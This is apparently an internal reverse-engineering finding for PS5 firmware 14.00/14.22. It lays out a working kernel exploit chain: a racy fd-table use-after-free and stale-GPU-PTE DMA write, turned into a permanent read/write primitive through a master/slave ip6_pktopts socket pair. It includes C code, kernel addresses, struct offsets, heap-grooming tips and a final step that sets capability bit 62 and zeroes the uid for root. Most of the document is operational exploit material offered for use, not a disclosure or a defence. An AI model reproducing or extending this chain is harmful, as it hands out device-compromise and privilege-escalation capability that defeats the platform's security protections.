# Non-racy kernel R/W for PS5 14.00/14.22 — reliability RE

**Target:** `14.22/kernel.elf`, unslid base `0xffffffff80210000`, `.text` byte-identical to 14.00.
**Live VA = static VA + slide** (`running_base − 0x80210000`). All addresses below are static.
**Method:** static only (rizin headless + strings). No ioctls issued. Offsets marked **[V]** verified
by disassembly this session; **[V-doc]** verified in a prior finding and spot-rechecked; **[I]** inferred.

---

## TL;DR — the recommendation (point 4)

Our current kernel R/W is **two fragile lotteries stacked**: (a) the fd-table UAF reclaim race
(`fdgrowtable` reclaiming a freed donor page, 5–30%), and (b) keeping a stale GPU PTE alive to
DMA kernel RAM. There is **no cleaner ioctl shortcut** — the entire dmem/GPU mapping surface is
bounds-confined to GPU memory (point 1 below), so the stale-PTE race is unavoidable *for the first
write*.

**So stop trying to make the race reliable. Spend it once.** Use a **single** arbitrary kernel
read + write (which the current GPU-DMA primitive already gives, in the one window it lands) to
install a **master/slave `ip6_pktopts` pair** (the SDK's `rwpair`). After that, **all** kernel
R/W is pure `getsockopt`/`setsockopt` on two UDP6 fds — **no race, no GPU, no ROP, no CFI, no
IF=0 window**, repeatable for the life of the process. Optionally also arm the **`rwpipe`** (pipe
primitive) in the same window for wide/bulk copies.

This converts an unreliable *per-boot* R/W into **one** unreliable step followed by a deterministic
steady state. Full bootstrap recipe in §5.

---

## 1. GPU / dmem ioctl surface — is there a direct kernel-VA map? **NO.**

Enumerated the full `cdevsw` table (147 devices, `d_version` magic `0x17122009`) and decompiled
every ungated+reachable `d_ioctl`/`d_mmap`. Cross-checked against `dmem-audit-*.md`,
`finding-dev-ioctl-hunt-2026-12-17.md`, `gc-exec-ioctl-map.md`.

| Surface | Handler | Result | Why it is NOT arbitrary kernel R/W |
|---|---|---|---|
| CPU dmem map (`/dev/dmem1` `ioctl 0xC0288011` + `mmap`) | `vm_dmem_map_segment_locked 0x805d4340` | **GPU-carve R/W only** | offset bounded to the ~4.25 GB carve (`< 0x5000000000`), overflow-safe subtraction per entry; `phys = seg_phys_base + (off−seg_base)` from a kernel-populated segment table. **Cannot address kernel RAM.** [V-doc] |
| `/dev/gc` `d_mmap` | `0x80930150` | fixed **16 KiB phys window** | `offset ≤ 0x3fff` → `paddr = *(gcdev+0x41148) + offset + 0x4000`, prot unchecked. Same global window for every non-system proc; layout = GPU **doorbell/MMIO aperture**, not kernel RAM. [V-doc] |
| `/dev/gc` submit (`0xc0108102`, `0xc020810c`) | `gc_submit_ring_work_count 0x80928c80`, `gc_submit_cmd_buffer 0x80928d80` | rings the gfx doorbell with **our** PM4 IBs | every DMA src/dst is translated through **our** VMID GPU page tables (`gc_insert_indirect_buffer 0x80e264d0` forces `VMID = ctx+0`). Reaches kernel RAM **only** via a GPU PTE pointing at a kernel page — i.e. the stale-PTE race. [V-doc] |

**Conclusion:** no ioctl gives arbitrary kernel-VA access with less setup than what we have. The
kernel-RAM GPU-DMA we rely on exists **only** because a GPU PTE for an mlock'd `vm_page` can
survive that page's free and re-use (the sole non-dmem GPU phys source that returns to the general
allocator — `finding-gpu-stale-pte.md`). That is the racy step and it has no clean substitute. The
right move is to escape GPU-DMA entirely after the first write (§5).

---

## 2. Verified kernel-RAM gadget inventory (what we pivot *to*)

### 2a. `struct socket` (dedicated UMA zone — the clean reclaim target) [V-doc]
- Zone: dedicated **"socket"** zone, `uma_zcreate("socket", size=0x568=1384, align=7, flags=0x420)`
  @ `0x80716780`; zone global `*0x837B0AF8`; `soalloc 0x80710480` → `uma_zalloc(..,M_WAITOK|M_ZERO)`.
  **Items packed at 1384-byte stride on each slab** — a `socket()` spray fills this one keg, so it
  is a far cleaner reclaim target than a shared malloc bucket.
- Offsets: `so_count +0x00` (u32, free-guard: `(so_count | so_state&0x4000)!=0` blocks free),
  `so_state +0x10`, **`so_pcb +0x18`** (→ inpcb), **`so_proto +0x28`** (→ protosw in `.data`,
  KASLR anchor), **`so_cred +0x318`** (= our `p_ucred`).

### 2b. `in6pcb` / `ip6_pktopts` — the master/slave R/W lever [V]
- `inpcb`: **`in6p_outputopts +0x120`** (→ pktopts), **`inp_lock +0x180`** (INP_WLOCK rwlock,
  32 B; zero it in a fake inpcb). Confirmed in `ip6_ctloutput 0x80840130` (`lea r14,[inpcb+0x180];
  rw_wlock`) and `ip6_pktopts_init_and_set 0x80841110` (`malloc(0xD0); mov [inpcb+0x120], rax`).
- `ip6_pktopts`: **0xD0 bytes**, `malloc(0xD0, …)` → **256-byte malloc zone**.
  **`ip6po_pktinfo +0x10`** (the pointer the 20-byte R/W dereferences), `ip6po_rthdr +0x18`.
- **Write primitive** (independently disassembled `setsockopt` dispatch `0x808419e0` → case 19
  `0x80841a4a` → body `0x80841d07` → store `0x80841dc4`):
  ```
  setsockopt(fd, IPPROTO_IPV6=41, IPV6_2292PKTINFO=19, src20, 20)
    optlen must == 20                         (0x80841a4a)
    src[0]  != 0xFF                           (0x80841d07  cmp byte[rsi],0xff → EINVAL)
    ifindex = *(u32*)(src+0x10)               (0x80841d15)
       ifindex == 0  → skip all iface checks  (0x80841d2b  jz 0x80841dc4)  ← use this
    dst = *(pktopts+0x10)                      (0x80841dc4  mov rax,[rcx+0x10])
       if dst==0: dst=malloc(20); *(pktopts+0x10)=dst   (0x80841de7/0x80841def)
    bcopy(src, dst, 20)                        (jmp 0x80841fe6)
  ```
  ⇒ pre-set `pktopts+0x10 = TARGET` gives a **20-byte write to TARGET** (16 free bytes
  `src[0..16]` with `src[0]!=0xFF`, then 4 bytes `src[16..20]` forced to the ifindex you choose,
  set = 0).
- **Read primitive** [V-doc]: `getsockopt(fd, IPPROTO_IPV6, IPV6_PKTINFO=46)` → `v28=*(inp+0x120)`
  → copyout **20 bytes** from `*(v28+0x10)`. Pre-set `pktopts+0x10 = TARGET` ⇒ 20-byte read of
  TARGET.
- **CFI-free:** leave `so_proto` pointing at the real inet6 protosw; `ip6_ctloutput 0x80840130`
  resolves through the real jump-table entry — no forged function pointer anywhere in this path.

### 2c. `struct pipe` — the wide (≤0x4000-byte) copy lever [V-doc]
`pipe_read 0x80a10250`, `pipe_write 0x80a10760`, `sizeof(struct pipe)=0x108`, pipepair `pp_mtx`
`lock_object` at `pair+0x210`, atomic field at `pair+0x228`.
`pipe_buffer`: `cnt +0x00`, `in +0x04`, `out +0x08`, `size +0x0c`, **`buffer(KVA) +0x10`**,
`pipe_pair +0xe8`, `state +0xf0`, `busy +0xf4`. Use `size=0x4000` to stay on the normal
copyout/copyin path. A parked `read()`/`write()` on a fake `pipe_buffer` = arbitrary kernel
read/write of up to 0x4000 bytes, survival-safe (one qword corruption, `rbx` used data-only, RA
untouched). Requires `fake+0xe8 = real parked pipe KVA` so the post-wake `mtx_unlock/lock` hit the
real `pp_mtx`.

---

## 3. The fd-table allocator — why the current reclaim is noisy (point 3)

Decompiled `fdalloc 0x809392e0` → `filedesc_grow_table 0x8093acc0` (the real `fdgrowtable`). [V]

**New ofiles table allocation:**
```
n   = (requested_nfiles + 0x3f) & ~0x3f          ; round up to multiple of 64   (0x8093acd4)
sz  = 48*n + 24                                   ; rdi = (n<<4) + (n<<4)*2 + 0x18 (0x8093acfc)
tbl = malloc(sz, M_FILEDESC"filedesc"@0x82446030, M_WAITOK|M_ZERO)   ; call 0x80e34bd0 (0x8093ad13)
*(u32*)tbl = n                                    ; nfiles header (0x8093ad1c)
bcopy(old+8, tbl+8, 48*old_n)                     ; call 0x80460ce0
bitmap = malloc(n/8, "filedesc", M_WAITOK|M_ZERO) ; only if NDSLOTS grew (0x8093ad68)
filedesc->fd_files (+0x00) = tbl ; ->fd_map (+0x20) = bitmap
if (old_n >= 21) old table threaded onto deferred-free list filedesc+0x90  (NOT freed now)
if (n     >= 128) free(old_bitmap)                ; call 0x80e34e80
```
- fdtable layout: `fd_files +0x00`, `fd_map +0x20`, `fd_nfiles +0x28`, FILEDESC `sx` lock `+0x40`;
  slot stride **0x30** (`fp @ slot+0x08`, fde flags `@ slot+0x30`). `struct file`: `f_ops +0x08`,
  `f_cred +0x10`, `f_type +0x20` (u16), `f_count +0x28` (u32). `fdrop 0x80939110`. [V-doc]
- The whole dup/close/install refcount cluster is **balanced/SAFE** (`fd-audit-core-dupclose.md`) —
  there is no double-free lever *inside* kern_descrip.c; the UAF we exploit comes from freeing the
  donor page under the table, not from a refcount bug.

**malloc routing** (`malloc 0x80e34bd0`, `KMEM_ZMAX = *0x82e3c8f0 = 0x10000`, page = **0x4000**): [V]
- `size <= 0x10000`: `idx = kmemsize[size]` (`@0x8400b460`) → `kmemzones[idx]` (`@0x82e3c390`) →
  `uma_zalloc 0x806446e0`. **Shared power-of-two "malloc-N" bucket.**
- `size  > 0x10000`: round to 0x4000 page, `kmem_malloc 0x80646ed0` — **page-granular, direct from
  the kernel map, NOT a shared bucket.**

Table sizes: `nfiles=64 → 3096 (0xC18) → 4096 zone`; `nfiles=128 → 6168 (0x1818) → 8192 zone`.
**Root cause of the unreliable reclaim:** the ofiles table is a plain `malloc` landing in a
system-wide shared UMA malloc bucket (4096/8192), so the freed donor competes with every other
same-size kernel allocation → non-deterministic reclaim, hence `tbB=-1`.

**If you insist on keeping the fd-table UAF, two ways to harden it (not the recommended path):**
1. **Jump the table over KMEM_ZMAX.** Grow to `nfiles ≥ ceil((0x10000−24)/48) = 1365 → rounds to
   1408` ⇒ `sz = 48*1408+24 = 67608 > 0x10000` ⇒ allocation bypasses the shared buckets and comes
   straight from `kmem_malloc` as full 0x4000 pages. The donor becomes a full page returned to the
   page allocator and the regrow pulls fresh pages → **page-granular, far more predictable** reclaim.
   [I — mechanism verified; land-rate gain to be measured on console.]
2. **Drain then carve.** Pre-allocate+LIFO-free many same-size (4096/8192) malloc objects to empty
   that bucket's per-CPU cache and free list, so the grow is forced to carve a *fresh* slab whose
   backing page you placed. [I]

But both still leave a race. Prefer §5.

---

## 4. Alternative sandbox-reachable R/W gadgets — assessment

- **pktopts (IPV6_PKTINFO master/slave):** ✅ best. CFI-free, data-only, 20-byte symmetric R/W,
  re-aimable by one `setsockopt` with **no further kernel writes**. Objects are `socket()`/
  `setsockopt()` — fully reachable from WebKit. This is the recommendation (§5).
- **pipe buffer R/W:** ✅ complementary. Wide copies (≤0x4000 B/op) for dumping/patching whole
  kernel structs. Needs a one-shot parked-thread-stack corruption (a second use of the first write)
  and a re-plantable fake `pipe_buffer`.
- **generic setsockopt write paths:** the IPV6 option table is the clean one; others
  (`SO_*`, TCP) copy into bounded pcb fields. No better arbitrary-write lever found than pktopts.
- **fd-table / file-object reclaim:** keep only as the *bootstrap* vehicle for the first write.

---

## 5. Bootstrap: one racy write → permanent `rwpair` (master/slave `ip6_pktopts`)

**Idea:** make the **master's** `ip6po_pktinfo` point at the **slave's** `ip6po_pktinfo` *field*.
Then `setsockopt(master)` writes an arbitrary 8-byte pointer into the slave's pktinfo pointer, and
`getsockopt(slave)`/`setsockopt(slave)` R/W at that pointer. Re-aiming is pure userland syscalls.

### Pre-stage (no race, cheap, before the fragile window)
```c
int M = socket(AF_INET6, SOCK_DGRAM, IPPROTO_UDP);   // master (pointer-setter)
int S = socket(AF_INET6, SOCK_DGRAM, IPPROTO_UDP);   // slave  (deref R/W)
char z[20] = {0}; z[0]=1;                             // z[0]!=0xFF, ifindex(z[16..20])=0
setsockopt(M, IPPROTO_IPV6, 19 /*IPV6_2292PKTINFO*/, z, 20);  // alloc P_M (0xD0) + inp_M+0x120
setsockopt(S, IPPROTO_IPV6, 19,                       z, 20);  // alloc P_S (0xD0) + inp_S+0x120
```

### One fragile GPU-DMA window: exactly 1 read + 1 write
Starting from a known kernel address of either socket (that is what the reclaimed-page primitive
yields; otherwise walk `curproc→fd_files[M]→fp→f_data = so`):
```
inp_M = GPUread(so_M + 0x18)       // so_pcb
P_M   = GPUread(inp_M + 0x120)     // in6p_outputopts
inp_S = GPUread(so_S + 0x18)
P_S   = GPUread(inp_S + 0x120)
GPUwrite(P_M + 0x10, P_S + 0x10)   // THE ONE WRITE: master.ip6po_pktinfo := &slave.ip6po_pktinfo
```
(These four reads are one GPU-DMA burst; only the final store is the single committing write. If
you can only land one write total, collapse the reads into the same GPU batch — reads never race.)

### Steady state — pure syscalls, non-racy, unlimited, re-aimable
```c
// aim the slave at kernel address A  (A low byte != 0xFF; else aim A-1 and shift window)
static void aim(int M, uint64_t A){
    char s[20]={0}; memcpy(s,&A,8);              // s[0]=A&0xFF must != 0xFF
    setsockopt(M, IPPROTO_IPV6, 19, s, 20);      // writes A into P_S+0x10
}
// read 20 bytes at A
aim(M,A); socklen_t l=20; getsockopt(S, IPPROTO_IPV6, 46 /*IPV6_PKTINFO*/, buf, &l);
// write <=16 bytes at A (bytes 16..20 land as ifindex=0)
aim(M,A); char w[20]={0}; memcpy(w,data,16); w[0]!=0xFF; setsockopt(S, IPPROTO_IPV6, 19, w, 20);
```

### Finish: cap-62 / root with the new primitive
```
U = GPUread(so_M + 0x318)           // so_cred == our p_ucred  (grab in the same window, or
                                    //   read ucred ptr later via the pktopts read of so_cred)
read20(U+0x60) -> caps                       // current capability block
write(U+0x60, (caps | (1ull<<62)))           // cap-62 set   (verify tail U+0x70 already 0)
write(U+0x00, 0)  // cr_uid/cr_ruid/cr_svuid = 0 for full root (optional, separate 20-B write)
```

### Why this is the reliable choice
- The `rwpair` lives in two normal fds; it **survives GPU reset/contention** and needs no PTE to
  stay stale. GPU-DMA is touched exactly once.
- Every steady-state op is `getsockopt`/`setsockopt` through the **real** `ip6_ctloutput` — no
  forged code pointer, no CFI jump-table violation, no IF=0 clean-resume window, no ROP.
- The reclaim lottery runs **once**; after the single committing write the exploit is deterministic.
- Optional: in the same window, also corrupt one parked pipe's `rbx` cell → `rwpipe` for ≤0x4000-B
  bulk copies (dump a whole `struct proc`, patch a jailbreak payload) where the 20-byte pktinfo
  window is too small.

---

## 6. Address appendix (static, base 0xffffffff80210000)

| sym | VA | note |
|---|---|---|
| malloc | 0xffffffff80e34bd0 | KMEM_ZMAX `*0x82e3c8f0=0x10000`; kmemsize `@0x8400b460`; kmemzones `@0x82e3c390`; uma_zalloc `0x806446e0`; kmem_malloc `0x80646ed0`; page 0x4000 |
| free | 0xffffffff80e34e80 | |
| fdalloc | 0xffffffff809392e0 | |
| filedesc_grow_table | 0xffffffff8093acc0 | ofiles = malloc(48*n+24,"filedesc"@0x82446030); n rounded to 64 |
| fdrop | 0xffffffff80939110 | |
| soalloc | 0xffffffff80710480 | socket zone `*0x837B0AF8`, size 0x568, zcreate `0x80716780` |
| ip6_ctloutput | 0xffffffff80840130 | reads so_pcb; locks inpcb+0x180 |
| ip6_pktopts_init_and_set | 0xffffffff80841110 | malloc(0xD0) → inpcb+0x120 |
| ipv6 setsockopt dispatch | 0xffffffff808419e0 | case 19 @0x80841a4a; store @0x80841dc4 |
| pipe_read / pipe_write | 0xffffffff80a10250 / 0xffffffff80a10760 | buffer KVA @ pipe_buffer+0x10 |
| gc submit (ring / cmd) | 0xffffffff80928c80 / 0xffffffff80928d80 | DMA in OUR VMID only |
| gc d_mmap | 0xffffffff80930150 | fixed 16 KiB MMIO window |

### Struct offsets (verified)
- `socket`: so_count +0x00, so_type +0x04, so_state +0x10, **so_pcb +0x18**, **so_proto +0x28**,
  **so_cred +0x318**; zone item 0x568.
- `inpcb`: **in6p_outputopts +0x120**, **inp_lock +0x180**.
- `ip6_pktopts` (0xD0): **ip6po_pktinfo +0x10**, ip6po_rthdr +0x18.
- `filedesc`: fd_files +0x00, fd_map +0x20, fd_nfiles +0x28, sx lock +0x40, deferred-free list +0x90;
  ofiles slot stride 0x30 (fp +0x08, fde flags +0x30).
- `file`: f_ops +0x08, f_cred +0x10, f_type +0x20(u16), f_count +0x28(u32).
- `pipe_buffer`: cnt +0x00, in +0x04, out +0x08, size +0x0c, buffer +0x10; pipe_pair +0xe8,
  state +0xf0, busy +0xf4; pp_mtx lock_object pair+0x210, atomic pair+0x228.

### Option constants
`IPPROTO_IPV6 = 41`, `IPV6_2292PKTINFO = 19` (write), `IPV6_PKTINFO = 46` (read),
`IPV6_RTHDR = 51`.
